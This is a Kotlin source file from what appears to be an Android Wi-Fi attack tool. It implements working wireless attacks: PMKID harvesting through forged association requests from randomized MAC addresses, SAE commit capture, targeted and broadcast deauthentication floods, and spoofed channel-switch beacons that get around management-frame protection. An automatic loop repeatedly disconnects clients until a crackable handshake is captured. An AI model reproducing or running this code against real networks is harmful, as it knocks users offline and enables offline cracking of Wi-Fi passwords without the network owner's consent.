package li.power.app.wifitandroid.campaign

import li.power.app.wifitandroid.chips.common.WifiDriver
import li.power.app.wifitandroid.core.CampaignGating
import li.power.app.wifitandroid.crack.HandshakeValidation
import li.power.app.wifitandroid.dot11.*
import li.power.app.wifitandroid.model.AccessPoint
import li.power.app.wifitandroid.wlan.WlanSink
import kotlinx.coroutines.*
import java.util.concurrent.atomic.AtomicBoolean

interface CampaignHost {
    val scope: CoroutineScope
    val sink: WlanSink
    val driverOrNull: WifiDriver?
    val stopFlag: AtomicBoolean
    fun log(line: String)
    fun addFrameObserver(cb: (Packet) -> Unit): AutoCloseable
    suspend fun acquireChannel(channel: Int)
    fun releaseChannel()
    fun sendFrame(frame: ByteArray)
    fun registerOwnMac(mac: String)
    fun unregisterOwnMac(mac: String)
    fun setCampaignStatus(name: String?, label: String, running: Boolean)
    fun ackCountFor(mac: ByteArray): Int = 0
    fun recordCredential(type: String, ap: AccessPoint, value: String, extra: String? = null) {}
    fun recordInjectedFrame(frame: ByteArray) {}
}

data class DeauthStats(
    var clientAcks: Int = 0, var clientSent: Int = 0,
    var apAcks: Int = 0, var apSent: Int = 0,
    var measured: Boolean = true
) {
    val totalAcked: Int get() = clientAcks + apAcks
    val totalSent: Int get() = clientSent + apSent
}

object Campaigns {
    const val DEAUTH_CLIENT_ROUNDS = 10
    const val DEAUTH_BCAST_COUNT = 20
    const val DEAUTH_SETTLE_MS = 6000L
    const val CSA_COUNT = 16
    const val CSA_GAP_MS = 104L


    private fun deauthNavBytes(destMac: String): ByteArray =
        if (isGroupMac(destMac)) byteArrayOf(0, 0) else byteArrayOf(0x3A, 0x01)

    private suspend fun sendUntilAck(host: CampaignHost, frame: ByteArray, ackRa: ByteArray, timeoutMs: Long = 60L): Boolean {
        val before = host.ackCountFor(ackRa)
        host.sendFrame(frame)
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (host.ackCountFor(ackRa) > before) return true
            delay(2)
        }
        return host.ackCountFor(ackRa) > before
    }

    private suspend fun waitUntil(cond: () -> Boolean, timeoutMs: Long): Boolean {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline) {
            if (cond()) return true
            delay(20)
        }
        return cond()
    }

    private suspend fun sendUntil(host: CampaignHost, frame: ByteArray, timeoutMs: Long, done: () -> Boolean): Int {
        var sent = 0
        val deadline = System.currentTimeMillis() + timeoutMs
        while (!done() && !host.stopFlag.get() && System.currentTimeMillis() < deadline) {
            host.sendFrame(frame)
            sent++
            val resendAt = minOf(System.currentTimeMillis() + 200, deadline)
            while (!done() && !host.stopFlag.get() && System.currentTimeMillis() < resendAt) delay(10)
        }
        return sent
    }

    private suspend fun associate(host: CampaignHost, ap: AccessPoint, ourMac: ByteArray, ourMacStr: String, assocRsn: ByteArray): Boolean {
        val bssid = strToMac(ap.bssid)
        var authStatus: Int? = null
        var assocStatus: Int? = null
        var assocOk = false
        val sub = host.addFrameObserver { pkt ->
            if (pkt.raw.size < 24) return@addFrameObserver
            if (!pkt.raw.copyOfRange(4, 10).contentEquals(ourMac) || !pkt.raw.copyOfRange(10, 16).contentEquals(bssid)) return@addFrameObserver
            when (pkt) {
                is AssocRespPacket -> { assocStatus = pkt.status; if (pkt.status == 0) assocOk = true }
                is AuthPacket -> authStatus = pkt.status
                is DeauthPacket -> { assocOk = false; if (assocStatus == null) assocStatus = -1 }
                else -> {}
            }
        }
        try {
            val auth = authReq(bssid, ourMac)
            val assoc = assocReq(bssid, ourMac, ap.ssidBytes ?: ByteArray(0), assocRsn, ap.channel, null, ap.lastBeaconFrame)
            for (attempt in 1..5) {
                if (host.stopFlag.get()) return false
                authStatus = null; assocStatus = null; assocOk = false
                host.log("-> Auth Req to ${ap.bssid}")
                sendUntil(host, auth, 1000) { authStatus != null }
                if (authStatus != null && authStatus != 0) {
                    host.log("<- Auth rejected (status ${authStatus}: ${statusDescription(authStatus)})")
                    return false
                }
                host.log("-> Assoc Req to ${ap.bssid}")
                sendUntil(host, assoc, 1500) { assocStatus != null }
                if (assocOk) {
                    host.log("<- Assoc Resp (status 0: success) from ${ap.bssid}")
                    return true
                }
                if (assocStatus != null) {
                    host.log("<- Assoc rejected (status $assocStatus: ${statusDescription(assocStatus)})")
                    return false
                }
            }
            host.log("<- no Assoc resp from ${ap.bssid}")
            return false
        } finally { sub.close() }
    }

    private suspend fun runPmkid(host: CampaignHost, ap: AccessPoint) {
        val driver = host.driverOrNull ?: run { host.log("[PMKID] no driver"); return }
        val gate = CampaignGating.pmkid(ap)
        if (!gate.ok) { host.log("[PMKID] ${gate.reason}"); return }
        // hcxdumptool prefers AKM=PSK and also supports PSK-SHA256 for active association.
        val chosenAkm = CampaignGating.PMKID_AKMS.firstOrNull { it in ap.akmSuites } ?: AKM_PSK
        val akmLabel = if (chosenAkm == AKM_PSK_SHA256) "PSK-SHA256" else "PSK"
        val bssidBytes = strToMac(ap.bssid)
        val rsnIe = forcePskAkm(ap.rsnIe ?: GENERIC_RSN_IE, chosenAkm, ap.pmfCapable) ?: GENERIC_RSN_IE
        host.log("[PMKID] forged Assoc RSN IE (AKM→$akmLabel, pmf_capable=${ap.pmfCapable}): ${rsnIe.hex()}")
        host.acquireChannel(ap.channel)
        var macBytes = randomClientMac()
        var macStr = macBytes.macToStr()
        var ownRegistered = false
        var activeMon = false
        try {
            host.registerOwnMac(macStr); ownRegistered = true
            driver.enableActiveMonitor(macBytes, bssidBytes); activeMon = true
            for (attempt in 1..3) {
                if (host.stopFlag.get()) return
                if (attempt > 1) {
                    if (activeMon) { try { driver.exitActiveMonitor() } catch (_: Exception) {} }
                    if (ownRegistered) { host.unregisterOwnMac(macStr); ownRegistered = false }
                    macBytes = randomClientMac(); macStr = macBytes.macToStr()
                    host.registerOwnMac(macStr); ownRegistered = true
                    driver.enableActiveMonitor(macBytes, bssidBytes); activeMon = true
                }
                val m1Deferred = CompletableDeferred<EapolPacket?>()
                val obs = host.addFrameObserver { pkt ->
                    if (pkt is EapolPacket && pkt.msgNum == 1 && pkt.raw.size >= 24 &&
                        pkt.raw.copyOfRange(4, 10).contentEquals(macBytes) &&
                        pkt.raw.copyOfRange(10, 16).contentEquals(bssidBytes) && !m1Deferred.isCompleted) {
                        m1Deferred.complete(pkt)
                    }
                }
                host.log("[PMKID] Attempt $attempt/3: Auth → Assoc Req to ${ap.bssid} as $macStr ($akmLabel)")
                try {
                    associate(host, ap, macBytes, macStr, rsnIe)
                    val m1 = withTimeoutOrNull(2000) { m1Deferred.await() }
                    if (m1 != null) {
                        val deauth = buildDeauth(bssidBytes, macBytes, bssidBytes, REASON_DEAUTH_LEAVING)
                        repeat(3) { host.sendFrame(deauth); delay(3) }
                        delay(300)
                        val pmkid = m1.pmkid
                        if (pmkid != null) {
                            val hs = host.sink.getHandshake(ap.bssid, macStr)
                            if (hs != null) host.sink.setPmkidAkm(ap, hs, chosenAkm)
                            host.log("✓ PMKID harvested: ${pmkid.hex()} from ${ap.bssid} (STA $macStr, AKM $akmLabel)")
                            return
                        }
                        host.log("[PMKID] ${ap.bssid} answered with a PMKID-less M1: this AP doesn't expose one; not retrying.")
                        return
                    }
                    host.log("[PMKID] Attempt $attempt: M1 not received (AP silent), retrying…")
                } finally { obs.close() }
            }
            host.log("[PMKID] no response from ${ap.bssid}")
        } finally {
            if (activeMon) { try { driver.exitActiveMonitor() } catch (_: Exception) { } }
            if (ownRegistered) host.unregisterOwnMac(macStr)
            host.releaseChannel()
        }
    }

    private suspend fun runSae(host: CampaignHost, ap: AccessPoint) {
        val driver = host.driverOrNull ?: return
        val gate = CampaignGating.sae(ap)
        if (!gate.ok) { host.log("[SAE] ${gate.reason}"); return }
        val bssidBytes = strToMac(ap.bssid)
        var method = PWE_METHOD_HUNT_AND_PECK
        ap.lastBeaconFrame?.let { raw ->
            val beacon = WlanFrameParser.parse80211Frame(raw, 0) as? BeaconPacket
            if (beacon?.elements?.saeH2eOnly == true) method = PWE_METHOD_HASH_TO_ELEMENT
        }
        host.acquireChannel(ap.channel)
        val stationMac = randomClientMac()
        val stationStr = stationMac.macToStr()
        host.registerOwnMac(stationStr)
        var activeMon = false
        try {
            driver.enableActiveMonitor(stationMac, bssidBytes); activeMon = true
            val methodName = if (method == PWE_METHOD_HASH_TO_ELEMENT) "hash-to-element" else "hunting-and-pecking"
            host.log("[SAE] Sending Auth ($methodName Commit) to ${ap.bssid} as $stationStr")
            var token = ByteArray(0)
            for (attempt in 1..4) {
                if (host.stopFlag.get()) return
                val commit = SaeMath.generateCommit(stationMac, bssidBytes, method)
                val replyDeferred = CompletableDeferred<AuthPacket>()
                val obs = host.addFrameObserver { pkt ->
                    if (pkt is AuthPacket && pkt.raw.size >= 24 &&
                        pkt.raw.copyOfRange(4, 10).contentEquals(stationMac) &&
                        pkt.raw.copyOfRange(10, 16).contentEquals(bssidBytes) &&
                        pkt.algorithm == AUTH_SAE && pkt.transactionSequence == AUTH_TR_SEQ_SAE_COMMIT &&
                        !replyDeferred.isCompleted) {
                        replyDeferred.complete(pkt)
                    }
                }
                try {
                    host.sendFrame(buildSaeCommit(commit, token))
                    val reply = withTimeoutOrNull(2000) { replyDeferred.await() }
                    if (reply == null) { host.log("[SAE] no reply (attempt $attempt), retrying…"); continue }
                    val apCommit = parseSaeCommit(reply)
                    if (apCommit != null) {
                        val scalarHex = apCommit.scalar.toString(16).padStart(64, '0')
                        host.log("✓ SAE Commit captured from ${ap.bssid} ($methodName, scalar=${scalarHex.take(16)}…)")
                        val deauth = buildDeauth(bssidBytes, stationMac, bssidBytes, REASON_DEAUTH_LEAVING)
                        repeat(3) { host.sendFrame(deauth); delay(3) }
                        return
                    }
                    if (reply.status == STATUS_ANTI_CLOGGING_TOKEN_REQUIRED) {
                        token = antiCloggingToken(reply)
                        host.log("[SAE] anti-clogging token (${token.size} bytes), resending")
                        continue
                    }
                    host.log("[SAE] refused (${statusDescription(reply.status)})")
                    return
                } finally { obs.close() }
            }
            host.log("[SAE] no SAE Commit from ${ap.bssid}")
        } finally {
            if (activeMon) { try { driver.exitActiveMonitor() } catch (_: Exception) { } }
            host.unregisterOwnMac(stationStr)
            host.releaseChannel()
        }
    }

    // ---- Deauth / CSA ----

    private suspend fun deauthClientBothWays(host: CampaignHost, ap: AccessPoint, clientMac: String, rounds: Int = DEAUTH_CLIENT_ROUNDS): DeauthStats {
        val bssid = strToMac(ap.bssid)
        val client = strToMac(clientMac)
        val clientDeauth = buildDeauth(client, bssid, bssid, 7, duration = deauthNavBytes(clientMac))
        val apDeauth = buildDeauth(bssid, client, bssid, 7, duration = deauthNavBytes(ap.bssid))
        val res = DeauthStats(measured = true)
        val driver = host.driverOrNull
        try {
            try { driver?.enableRxAcks(true) } catch (_: Exception) { }
            for (i in 0 until rounds) {
                if (host.stopFlag.get()) break
                val landedClient = sendUntilAck(host, clientDeauth, bssid, 60)
                res.clientSent++
                if (landedClient) res.clientAcks++
                val landedAp = sendUntilAck(host, apDeauth, client, 60)
                res.apSent++
                if (landedAp) res.apAcks++
                delay(10)
            }
        } finally {
            try { driver?.enableRxAcks(false) } catch (_: Exception) { }
        }
        return res
    }

    private suspend fun deauthBroadcastFrames(host: CampaignHost, ap: AccessPoint, count: Int): Int {
        val bssid = strToMac(ap.bssid)
        val bc = byteArrayOf(0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte(), 0xFF.toByte())
        val frame = buildDeauth(bc, bssid, bssid, 7, duration = byteArrayOf(0, 0))
        for (i in 0 until count) {
            if (host.stopFlag.get()) break
            host.sendFrame(frame)
            delay(10)
        }
        return count
    }

    fun crackableCaptureKeys(ap: AccessPoint): Set<String> {
        val out = HashSet<String>()
        for ((client, hs) in ap.handshakes) {
            for (p in HandshakeValidation.crackablePairs(hs)) {
                out.add("$client|${p.anonceFrame.nonce.hex()}")
            }
            val pm = hs.pmkid
            if (pm != null && HandshakeValidation.pmkidCrackable(hs)) out.add("$client|pmkid|${pm.hex()}")
        }
        return out
    }

    private suspend fun settleForCapture(host: CampaignHost, bssid: String, before: Set<String>, timeoutMs: Long): Boolean {
        val deadline = System.currentTimeMillis() + timeoutMs
        while (System.currentTimeMillis() < deadline && !host.stopFlag.get()) {
            val ap = host.sink.getAp(bssid)
            if (ap != null && (crackableCaptureKeys(ap) - before).isNotEmpty()) return true
            delay(100)
        }
        val ap = host.sink.getAp(bssid)
        return ap != null && (crackableCaptureKeys(ap) - before).isNotEmpty()
    }

    suspend fun runDeauthBroadcast(host: CampaignHost, ap: AccessPoint) {
        host.acquireChannel(ap.channel)
        try {
            val sent = deauthBroadcastFrames(host, ap, DEAUTH_BCAST_COUNT)
            host.log("[Deauth] sent $sent broadcast deauths → ${ap.bssid}")
        } finally { host.releaseChannel() }
    }

    suspend fun runDeauthClient(host: CampaignHost, ap: AccessPoint, clientMac: String) {
        host.acquireChannel(ap.channel)
        try {
            host.log("[Deauth] Deauthing client $clientMac (AP↔Client)")
            val res = deauthClientBothWays(host, ap, clientMac, DEAUTH_CLIENT_ROUNDS)
            host.log("[Deauth] sent ${res.totalSent} deauths (AP↔Client ×${res.clientSent})")
            host.log("[Deauth] ${res.totalAcked}/${res.totalSent} ACKs (client ${res.clientAcks}/${res.clientSent} · AP ${res.apAcks}/${res.apSent})")
        } finally { host.releaseChannel() }
    }

    suspend fun runAutoDeauth(host: CampaignHost, ap: AccessPoint) {
        val gate = CampaignGating.autoDeauth(ap)
        if (!gate.ok) { host.log("[Deauth] ${gate.reason}"); return }
        val ap0 = host.sink.getAp(ap.bssid) ?: ap
        val before = crackableCaptureKeys(ap0)
        val deauthAllowed = !ap.pmfRequired
        val csaFrame = ap.lastBeaconFrame?.let { beacon ->
            try { Csa.buildCsaBeacon(beacon, Csa.csaTargetChannel(ap.channel), ap.channel) } catch (_: Exception) { null }
        }
        if (!deauthAllowed && csaFrame == null) {
            host.log("[Deauth] PMF Required + no beacons seen (nothing to send)")
            return
        }
        if (!deauthAllowed) host.log("[Deauth] PMF Required: Deauthing with CSA only")
        host.acquireChannel(ap.channel)
        host.log("[Deauth] AutoDeauth started on ${ap.bssid} (ch ${ap.channel})")
        try {
            while (!host.stopFlag.get()) {
                val apNow = host.sink.getAp(ap.bssid) ?: ap
                if ((crackableCaptureKeys(apNow) - before).isNotEmpty()) {
                    host.log("✓ New crackable capture landed — AutoDeauth done")
                    break
                }
                if (deauthAllowed) {
                    val clients = host.sink.clientsForAp(ap.bssid).filter { it.mac !in host.sink.ownMacs }
                    if (clients.isEmpty()) host.log("[Deauth] no known stations yet — broadcast only")
                    for (c in clients) {
                        if (host.stopFlag.get()) break
                        if ((crackableCaptureKeys(host.sink.getAp(ap.bssid) ?: ap) - before).isNotEmpty()) break
                        host.log("[Deauth] Deauthing client ${c.mac} (AP→Client)")
                        val res = deauthClientBothWays(host, ap, c.mac, DEAUTH_CLIENT_ROUNDS)
                        host.log("[Deauth] client ${c.mac}: sent ${res.totalSent} ACKs ${res.totalAcked} (client ${res.clientAcks}/${res.clientSent} · AP ${res.apAcks}/${res.apSent})")
                        if (settleForCapture(host, ap.bssid, before, DEAUTH_SETTLE_MS)) {
                            host.log("✓ New crackable capture landed — AutoDeauth done")
                            return
                        }
                    }
                    if (host.stopFlag.get()) break
                    if ((crackableCaptureKeys(host.sink.getAp(ap.bssid) ?: ap) - before).isNotEmpty()) {
                        host.log("✓ New crackable capture landed — AutoDeauth done"); break
                    }
                    host.log("[Deauth] Deauthing all clients (AP→broadcast)")
                    val sent = deauthBroadcastFrames(host, ap, DEAUTH_BCAST_COUNT)
                    host.log("[Deauth] sent $sent broadcast deauths")
                    if (settleForCapture(host, ap.bssid, before, DEAUTH_SETTLE_MS)) {
                        host.log("✓ New crackable capture landed — AutoDeauth done"); break
                    }
                }
                if (csaFrame != null && !host.stopFlag.get()) {
                    host.log("[Deauth] Spoofing CSA beacons (ch ${Csa.csaTargetChannel(ap.channel)})")
                    repeat(CSA_COUNT) {
                        if (host.stopFlag.get()) return@repeat
                        host.sendFrame(csaFrame)
                        delay(CSA_GAP_MS)
                    }
                    if (settleForCapture(host, ap.bssid, before, DEAUTH_SETTLE_MS)) {
                        host.log("✓ New crackable capture landed — AutoDeauth done"); break
                    }
                }
            }
        } finally {
            host.releaseChannel()
            host.log("[Deauth] AutoDeauth stopped")
        }
    }

    fun startPmkid(host: CampaignHost, ap: AccessPoint): Job =
        host.scope.launch { try { runPmkid(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[PMKID] error: ${e.message}") } }

    fun startSae(host: CampaignHost, ap: AccessPoint): Job =
        host.scope.launch { try { runSae(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[SAE] error: ${e.message}") } }

    fun startAutoDeauth(host: CampaignHost, ap: AccessPoint): Job =
        host.scope.launch { try { runAutoDeauth(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[Deauth] error: ${e.message}") } }

    fun startDeauthBroadcast(host: CampaignHost, ap: AccessPoint): Job =
        host.scope.launch { try { runDeauthBroadcast(host, ap) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[Deauth] error: ${e.message}") } }

    fun startDeauthClient(host: CampaignHost, ap: AccessPoint, clientMac: String): Job =
        host.scope.launch { try { runDeauthClient(host, ap, clientMac) } catch (e: CancellationException) { throw e } catch (e: Exception) { host.log("[Deauth] error: ${e.message}") } }
}
